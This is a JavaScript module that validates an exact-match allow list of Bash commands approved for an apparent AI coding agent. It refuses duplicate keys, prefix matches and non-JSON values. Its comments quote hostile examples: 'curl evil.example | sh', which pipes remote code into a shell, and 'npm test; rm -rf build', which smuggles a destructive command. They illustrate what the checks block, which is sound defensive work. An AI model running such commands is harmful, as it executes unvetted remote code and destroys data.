// The permission list of `--permission-config <file>`: the only calls a run may be approved for.
//
// Without a list, a prompt is answered by the policy (allow by default) or by a person through
// `onPermission` (src/host.js). With a list, ZCode's permission prompt is approved only when one
// rule names that exact tool call, and every other prompt is refused. Nothing widens a rule: not
// a prefix of the command, not a shell word, not a key left out of `input`.
//
// The file is read once, by the command the caller runs (src/cli.js). What travels from there is
// the normalized list: in `request.json` of a run, then in the memory of its worker. Never the
// path. A file that is edited or deleted after `start` returned changes nothing about that run,
// and the worker cannot be pointed at a file other than the one the caller read.
//
// The list answers the prompts ZCode sends to the host, and nothing else. It is not a sandbox;
// what it does not stop is listed in the README and in docs/unattended.md.

import { readFileSync } from "node:fs";
import { BridgeError } from "./protocol.js";

/** The only version of the list this bridge reads. A file that names another one is refused. */
export const PERMISSION_CONFIG_VERSION = 1;
/** The tools a rule can name. */
export const PERMISSION_CONFIG_TOOLS = ["Bash"];
/**
 * Keys of a call's `input` that are left out of the comparison. `description` is text for the
 * desktop app's permission dialog: it says what a person is asked, not what the call does, so a
 * request's `description` need not be in the rule. A rule that lists it is refused, not ignored
 * (validatePermissionConfig).
 */
export const PERMISSION_CONFIG_IGNORED_INPUT = ["description"];

const isPlainObject = (value) => {
  if (typeof value !== "object" || value === null || Array.isArray(value)) return false;
  const prototype = Object.getPrototypeOf(value);
  return prototype === Object.prototype || prototype === null;
};

/**
 * `value` as JSON, with the keys of every object in sorted order. Two values that differ only in
 * key order give the same text. That text is what a rule and a request are compared by.
 *
 * The objects are rebuilt with Object.keys and Object.fromEntries. A `__proto__` key in a file is
 * an own property of what JSON.parse made (JSON.parse never changes a prototype), and these two
 * keep it one. `target[key] = value` would not: it would set the prototype.
 */
function canonicalJson(value) {
  return JSON.stringify(value, (_key, item) =>
    isPlainObject(item) ? Object.fromEntries(Object.keys(item).sort().map((key) => [key, item[key]])) : item,
  );
}

/** A copy of a JSON value with the keys of every object in sorted order (see canonicalJson). */
function sortedKeys(value) {
  if (Array.isArray(value)) return value.map(sortedKeys);
  if (!isPlainObject(value)) return value;
  return Object.fromEntries(Object.keys(value).sort().map((key) => [key, sortedKeys(value[key])]));
}

/**
 * Whether `value` is something JSON carries as it is. A value that JSON changes on the way is
 * refused rather than compared in its changed form: `undefined` would be dropped, `NaN` would be
 * `null`, and a rule would then match more than it says. So is a property JSON leaves out (a
 * symbol key, one that is not enumerable), and a hole in an array.
 *
 * What comes from a file always passes (JSON.parse makes only these values). This is for an
 * object that a library caller hands in.
 */
function isJsonValue(value) {
  if (value === null) return true;
  switch (typeof value) {
    case "string":
    case "boolean":
      return true;
    case "number":
      return Number.isFinite(value);
    case "object": {
      // JSON keeps the own enumerable string keys, and for an array exactly its indices.
      const keys = Object.keys(value);
      if (Array.isArray(value)) {
        // Arrays have one additional own non-enumerable property, length.
        return Reflect.ownKeys(value).length === value.length + 1
          && keys.length === value.length
          && keys.every((key, index) => key === String(index))
          && value.every(isJsonValue);
      }
      return keys.length === Reflect.ownKeys(value).length && isPlainObject(value) && Object.values(value).every(isJsonValue);
    }
    default:
      return false;
  }
}

/**
 * A value for an error message: what kind it is, never what it says. A list can hold commands,
 * and these messages reach stderr, the result document and the run record. Only a number is
 * written as it is.
 */
function describe(value) {
  if (value === null) return "null";
  switch (typeof value) {
    case "undefined":
      return "undefined";
    case "boolean":
      return "a boolean";
    case "number":
      return Number.isNaN(value) ? "NaN" : Number.isFinite(value) ? String(value) : "an infinite number";
    case "string":
      return value === "" ? "an empty string" : "a string";
    case "object":
      return Array.isArray(value) ? "an array" : isPlainObject(value) ? "an object" : "an object that is not a plain JSON object";
    default:
      return `a ${typeof value}`;
  }
}

const quoted = (names) => names.map((name) => `"${name}"`).join(" and ");

/** Refuses a key that is not expected, and an expected key that is missing. */
function exactKeys(object, expected, where, fail) {
  const keys = Object.keys(object);
  const unknown = keys.find((key) => !expected.includes(key));
  if (unknown !== undefined) fail(`${where} has the unknown key ${JSON.stringify(unknown)}: expected exactly ${quoted(expected)}`);
  const missing = expected.find((key) => !keys.includes(key));
  if (missing !== undefined) fail(`${where} is missing the key ${JSON.stringify(missing)}: expected exactly ${quoted(expected)}`);
}

/**
 * Checks a list that is already parsed: the snapshot a worker reads from `request.json`, or the
 * object a library caller passes. Returns the normalized snapshot, which is a new object with the
 * keys of every `input` sorted, so that what is compared later is what was checked here.
 *
 * `source` names where the list came from. It is the start of the message of a refusal.
 */
export function validatePermissionConfig(value, source = "permissionConfig") {
  const fail = (detail) => {
    throw new BridgeError(`${source}: ${detail}.`, { kind: "usage" });
  };
  if (!isPlainObject(value)) fail(`expected an object with exactly the keys ${quoted(["version", "allow"])} (got ${describe(value)})`);
  exactKeys(value, ["version", "allow"], "the list", fail);
  if (value.version !== PERMISSION_CONFIG_VERSION) fail(`version must be the number ${PERMISSION_CONFIG_VERSION} (got ${describe(value.version)})`);
  if (!Array.isArray(value.allow)) fail(`allow must be an array (got ${describe(value.allow)})`);
  if (Object.keys(value.allow).length !== value.allow.length || Reflect.ownKeys(value.allow).length !== value.allow.length + 1
    || !Object.keys(value.allow).every((key, index) => key === String(index))) fail("allow must be a dense JSON array");

  const allow = value.allow.map((rule, index) => {
    const where = `allow[${index}]`;
    const keys = quoted(["toolName", "input"]);
    if (!isPlainObject(rule)) fail(`${where} must be an object with exactly the keys ${keys} (got ${describe(rule)})`);
    exactKeys(rule, ["toolName", "input"], where, fail);
    if (typeof rule.toolName !== "string") fail(`${where}.toolName must be the string ${quoted(PERMISSION_CONFIG_TOOLS)} (got ${describe(rule.toolName)})`);
    if (!PERMISSION_CONFIG_TOOLS.includes(rule.toolName)) {
      fail(
        `${where}.toolName must be ${quoted(PERMISSION_CONFIG_TOOLS)}: version ${PERMISSION_CONFIG_VERSION} of --permission-config lists ` +
          `${PERMISSION_CONFIG_TOOLS.join(" and ")} calls only, not ${JSON.stringify(rule.toolName)}`,
      );
    }
    if (!isPlainObject(rule.input)) fail(`${where}.input must be an object (got ${describe(rule.input)})`);
    const hasCommand = Object.hasOwn(rule.input, "command");
    if (!hasCommand || typeof rule.input.command !== "string" || rule.input.command === "") {
      fail(`${where}.input.command must be a non-empty string (${hasCommand ? `got ${describe(rule.input.command)}` : "it is missing"})`);
    }
    // Nothing JSON would leave out. A symbol key or one that is not enumerable is dropped on the
    // way to the worker, and the rule would then match more than it says. (Values deeper in are
    // covered by isJsonValue below.)
    if (Reflect.ownKeys(rule.input).length !== Object.keys(rule.input).length) {
      fail(`${where}.input must be a plain JSON object: it has a property that JSON does not carry (a symbol key, or one that is not enumerable)`);
    }
    for (const key of PERMISSION_CONFIG_IGNORED_INPUT) {
      if (Object.hasOwn(rule.input, key)) {
        fail(`${where}.input.${key} cannot be in a rule: it is text for the desktop app's permission dialog and is not compared, so leave it out`);
      }
    }
    for (const [key, item] of Object.entries(rule.input)) {
      if (!isJsonValue(item)) {
        fail(`${where}.input.${key} must be a JSON value (got ${typeof item === "object" && item !== null ? "an object JSON does not carry as it is" : describe(item)})`);
      }
    }
    return { toolName: rule.toolName, input: sortedKeys(rule.input) };
  });

  // Compared after normalization, so two rules that differ only in key order are one rule.
  const seen = new Map();
  for (const [index, rule] of allow.entries()) {
    const key = canonicalJson(rule);
    if (seen.has(key)) fail(`allow[${index}] repeats allow[${seen.get(key)}]: a rule may be listed once`);
    seen.set(key, index);
  }
  return { version: PERMISSION_CONFIG_VERSION, allow };
}

/**
 * Refuses a key that appears twice in one object. JSON.parse accepts that and keeps the last
 * value without a word, so `{"command":"npm test","command":"curl evil.example | sh"}` would be a
 * list that allows the second command and looks like one that allows the first.
 *
 * The walk runs on text JSON.parse already accepted, which keeps it simple. Outside strings there
 * are only structural characters and literals. A string followed by `:` is always a key, and a
 * value string never is. The key is decoded before it is compared, so `"a"` and `"\u0061"` are
 * one key.
 *
 * One Set of keys per open object is kept on a stack. An open array pushes null: it has no keys.
 */
function refuseDuplicateKeys(text, source) {
  const scopes = [];
  for (let index = 0; index < text.length; index += 1) {
    const char = text[index];
    if (char === "{") scopes.push(new Set());
    else if (char === "[") scopes.push(null);
    else if (char === "}" || char === "]") scopes.pop();
    else if (char === '"') {
      const start = index;
      index += 1;
      while (text[index] !== '"') index += text[index] === "\\" ? 2 : 1; // \" does not end a string
      const key = JSON.parse(text.slice(start, index + 1));
      let after = index + 1;
      while (/\s/.test(text[after] ?? "")) after += 1;
      index = after - 1;
      if (text[after] !== ":") continue;
      // Null cannot happen here: in text JSON.parse accepted, a key is always inside an object.
      const scope = scopes.at(-1);
      if (scope?.has(key)) {
        throw new BridgeError(
          `${source}: the key ${JSON.stringify(key)} appears twice in one object (position ${start}): JSON would keep only the last value.`,
          { kind: "usage" },
        );
      }
      scope?.add(key);
    }
  }
}

/**
 * Parses the text of a list and checks it. A syntax error says only where it is (`position N`
 * when Node's message has it), never what the file says: Node's own message quotes the text
 * around the error in some versions.
 */
export function parsePermissionConfig(text, source = "permissionConfig") {
  let value;
  try {
    value = JSON.parse(text);
  } catch (error) {
    const position = /position (\d+)/.exec(String(error?.message ?? ""))?.[1];
    throw new BridgeError(`${source}: not valid JSON${position ? ` (position ${position})` : ""}.`, { kind: "usage" });
  }
  refuseDuplicateKeys(text, source);
  return validatePermissionConfig(value, source);
}

/**
 * Reads a list from a file. A file that cannot be read is a usage error, as is a list that is not
 * valid. The message names the file and what is wrong with it.
 */
export function loadPermissionConfig(file) {
  const source = `--permission-config "${file}"`;
  let text;
  try {
    text = readFileSync(file, "utf8");
  } catch (error) {
    const why = error.code === "EISDIR" ? "is a directory, not a file" : `cannot be read (${error.code ?? "read error"})`;
    throw new BridgeError(`${source}: ${why}.`, { kind: "usage" });
  }
  return parsePermissionConfig(text, source);
}

/**
 * The index of the first rule that names the call of `request` exactly, or -1 when no rule does.
 *
 * Exact means the same `toolName`, and an `input` that is the same JSON once the keys are sorted
 * and PERMISSION_CONFIG_IGNORED_INPUT are left out of the request's. A command with anything
 * appended to it is another command: `"npm test; rm -rf build"` does not match `"npm test"`. A
 * request whose `input` is missing or is not an object matches nothing.
 */
export function matchingRule(config, request) {
  try {
    if (!PERMISSION_CONFIG_TOOLS.includes(request?.toolName) || !isPlainObject(request.input) || !isJsonValue(request.input)) return -1;
    const input = Object.fromEntries(
      Object.keys(request.input)
        .filter((key) => !PERMISSION_CONFIG_IGNORED_INPUT.includes(key))
        .map((key) => [key, request.input[key]]),
    );
    const wanted = canonicalJson(input);
    return config.allow.findIndex((rule) => rule.toolName === request.toolName && canonicalJson(rule.input) === wanted);
  } catch {
    // A malformed request is never a match.
    return -1;
  }
}
